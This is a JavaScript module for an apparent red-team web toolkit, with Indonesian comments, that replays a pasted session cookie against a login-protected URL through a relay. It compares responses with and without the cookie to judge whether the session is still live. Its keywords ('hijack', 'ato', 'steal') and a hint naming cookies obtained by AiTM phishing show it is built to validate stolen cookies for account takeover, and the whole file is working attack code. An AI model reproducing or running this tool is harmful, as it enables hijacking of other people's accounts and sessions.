import { h as T } from '../../core.js';
import { unduh, laporanMarkdown } from '../../osint-net.js';

export const meta = {
  id: 'session-replay',
  name: 'Session Replay',
  cat: 'redteam',
  icon: '🍪',
  desc: 'Tempel cookie sesi, uji ke halaman terkunci: sesi masih hidup atau sudah mati.',
  keywords: 'cookie,session,replay,hijack,ato,login,redteam,steal',
  since: '6.23.0',
  online: true,
};

/* Cara kerja: ambil URL dua kali lewat relay — tanpa cookie dan dengan
   cookie. Kalau hasilnya berbeda (status, ukuran, atau penanda login),
   berarti cookie itu masih berlaku. Ini pembuktian, bukan asumsi. */

export function render(root) {
  const inUrl = T.input('url', 'https://target/halaman-terkunci');
  const inCookie = T.input('text', 'cookie mentah: name=value; name2=value2');
  const inPenanda = T.input('text', 'kata yang HANYA muncul kalau sudah login (opsional, mis. "Logout")');
  const inRelay = T.input('url', 'relay (wajib)');
  const inBatas = T.input('number', 'pakai UA ke (0-5)');
  inBatas.value = '0';
  const status = T.el('<div class="hint" style="margin:6px 0 0;white-space:pre-line" aria-live="polite"></div>');
  const box = T.out();
  const btn = T.btn('Uji sesi', jalan, true);
  let hasil = null;

  function relay() {
    const v = inRelay.value.trim() || (localStorage.getItem('osint.relay') || '');
    return v ? v.replace(/\/+$/, '') : null;
  }

  async function ambil(url, cookie, ua) {
    const r = relay();
    if (!r) return null;
    let u = r + '?url=' + encodeURIComponent(url);
    if (Number.isFinite(ua)) u += '&ua=' + ua;
    if (cookie) u += '&cookie=' + encodeURIComponent(cookie);
    const c = new AbortController();
    const t = setTimeout(() => c.abort(), 18000);
    const kerja = (async () => {
      const res = await fetch(u, { signal: c.signal });
      const teks = await res.text();
      return { status: res.status, teks };
    })();
    try {
      const h = await Promise.race([
        kerja,
        new Promise((_, tolak) => setTimeout(() => tolak(new Error('timeout')), 15000)),
      ]);
      clearTimeout(t);
      return h;
    } catch (e) {
      clearTimeout(t);
      try { c.abort(); } catch (x) { /* sudah */ }
      return null;
    }
  }

  async function jalan() {
    const url = inUrl.value.trim();
    const cookie = inCookie.value.trim();
    if (!/^https?:\/\//i.test(url)) { T.notice(box, T.esc('URL harus diawali https://'), 'error'); return; }
    if (!cookie) { T.notice(box, T.esc('Tempel cookie dulu (name=value; ...).'), 'error'); return; }
    if (!relay()) { T.notice(box, T.esc('Isi relay dulu.'), 'error'); return; }
    try { localStorage.setItem('osint.relay', inRelay.value.trim()); } catch (e) { /* penuh */ }

    btn.disabled = true;
    T.hide(box);
    const ua = Number(inBatas.value);
    try {
      status.textContent = 'Mengambil tanpa cookie (pembanding)…';
      const tanpa = await ambil(url, '', ua);
      status.textContent = 'Mengambil dengan cookie…';
      const dengan = await ambil(url, cookie, ua);
      if (!dengan) { T.notice(box, T.esc('Permintaan dengan cookie gagal — relay atau target menolak.'), 'error'); status.textContent = ''; return; }

      const penanda = inPenanda.value.trim();
      const bedaStatus = tanpa ? tanpa.status !== dengan.status : true;
      const bedaUkuran = tanpa ? Math.abs((tanpa.teks || '').length - (dengan.teks || '').length) : 0;
      const penandaMuncul = penanda ? (dengan.teks || '').includes(penanda) : false;
      const penandaTidakMunculTanpa = penanda && tanpa ? !(tanpa.teks || '').includes(penanda) : false;

      /* Bukti paling kuat: nilai cookie benar-benar terbaca oleh server. */
      const nilaiCookie = cookie.split(';').map((c) => c.split('=').slice(1).join('=').trim())
        .filter((v) => v && v.length >= 3);
      const cookieTerbaca = nilaiCookie.some((v) => (dengan.teks || '').includes(v));

      let putusan = 'tidak jelas';
      if (cookieTerbaca) putusan = 'SESI DIKENALI (cookie terbaca server)';
      else if (penanda && penandaMuncul) putusan = 'SESI HIDUP';
      else if (bedaStatus) putusan = 'SESI HIDUP (status beda)';
      else if (bedaUkuran > 200) putusan = 'kemungkinan hidup (isi beda ' + bedaUkuran + ' byte)';
      else if (tanpa && tanpa.status >= 300 && tanpa.status < 400) putusan = 'SESI HIDUP (tanpa cookie dialihkan)';
      else putusan = 'kemungkinan mati / tidak berpengaruh';

      hasil = { url, putusan, tanpa, dengan, penanda, bedaUkuran };

      T.show(box, '');
      box.appendChild(T.calcResult({
        big: putusan,
        label: 'Hasil uji cookie terhadap ' + url.replace(/^https?:\/\//, '').slice(0, 50),
        rows: [
          ['Tanpa cookie', tanpa ? ('HTTP ' + tanpa.status + ' · ' + (tanpa.teks || '').length + ' B') : 'gagal'],
          ['Dengan cookie', 'HTTP ' + dengan.status + ' · ' + (dengan.teks || '').length + ' B'],
          ['Selisih ukuran', bedaUkuran + ' byte'],
          ['Penanda login', penanda || 'tidak diisi'],
          ['Penanda muncul', penanda ? (penandaMuncul ? 'ya' : 'tidak') : '-'],
        ],
        explain: /^SESI /.test(putusan)
          ? 'Cookie ini masih berlaku. Server memberi jawaban berbeda saat cookie dikirim — artinya sesi dikenali.'
          : 'Belum bisa dipastikan. Isi "penanda login" (kata yang hanya muncul setelah login) supaya putusannya tegas.',
        note: 'Pembanding tanpa cookie adalah kuncinya: kalau dua-duanya identik, cookie tidak berpengaruh. Perbedaan ≥500 byte atau status berbeda sudah jadi bukti kuat.',
      }));

      if (tanpa) {
        const cmp = T.el('<details style="margin-top:10px"><summary style="cursor:pointer;font-size:13px;font-weight:650">Bandingkan potongan isi</summary></details>');
        const isi = T.el('<div style="padding-top:6px"></div>');
        isi.innerHTML = '<div class="hint" style="margin-bottom:4px">tanpa cookie:</div>'
          + '<pre class="pre" style="white-space:pre-wrap;font-size:11px;max-height:120px;overflow:auto">' + T.esc((tanpa.teks || '').slice(0, 400)) + '</pre>'
          + '<div class="hint" style="margin:6px 0 4px">dengan cookie:</div>'
          + '<pre class="pre" style="white-space:pre-wrap;font-size:11px;max-height:120px;overflow:auto">' + T.esc((dengan.teks || '').slice(0, 400)) + '</pre>';
        cmp.appendChild(isi);
        box.appendChild(cmp);
      }

      box.appendChild(T.row(
        T.btn('Unduh laporan', () => unduh(laporanMarkdown('Uji cookie sesi', [
          { judul: 'Ringkasan', baris: ['URL: ' + url, 'Putusan: ' + putusan, 'Selisih ukuran: ' + bedaUkuran + ' B'] },
          { judul: 'Pembanding', tabel: [['kondisi', 'status', 'ukuran'], ['tanpa cookie', tanpa ? tanpa.status : '-', tanpa ? (tanpa.teks || '').length : '-'], ['dengan cookie', dengan.status, (dengan.teks || '').length]] },
        ]), 'session-replay.md', 'text/markdown')),
      ));
      status.textContent = 'Selesai: ' + putusan;
    } catch (e) {
      T.notice(box, T.esc('Gagal: ' + ((e && e.message) || 'tidak diketahui')), 'error');
      status.textContent = '';
    } finally {
      btn.disabled = false;
    }
  }

  let r = '';
  try { r = localStorage.getItem('osint.relay') || ''; } catch (e) { r = ''; }
  inRelay.value = r;

  root.appendChild(T.row(btn));
  root.appendChild(status);
  root.appendChild(T.field('URL terkunci', inUrl, 'Halaman yang butuh login — bukan halaman loginnya.'));
  root.appendChild(T.field('Cookie', inCookie, 'Hasil dari AiTM, devtools, atau browser sendiri. Disimpan hanya di sesi ini.'));
  root.appendChild(T.field('Penanda login', inPenanda, 'Kata yang hanya muncul saat sudah login — ini yang bikin putusan tegas.'));
  root.appendChild(T.field('Relay', inRelay, 'Wajib. CLONE_ALL=1 + dukungan ?cookie=.'));
  root.appendChild(T.field('UA ke-N', inBatas, 'Coba ganti kalau target menolak UA tertentu.'));
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Nol perubahan data: hanya GET. Cookie tidak dikirim ke mana pun selain target lewat relay milikmu.</p>'));
}
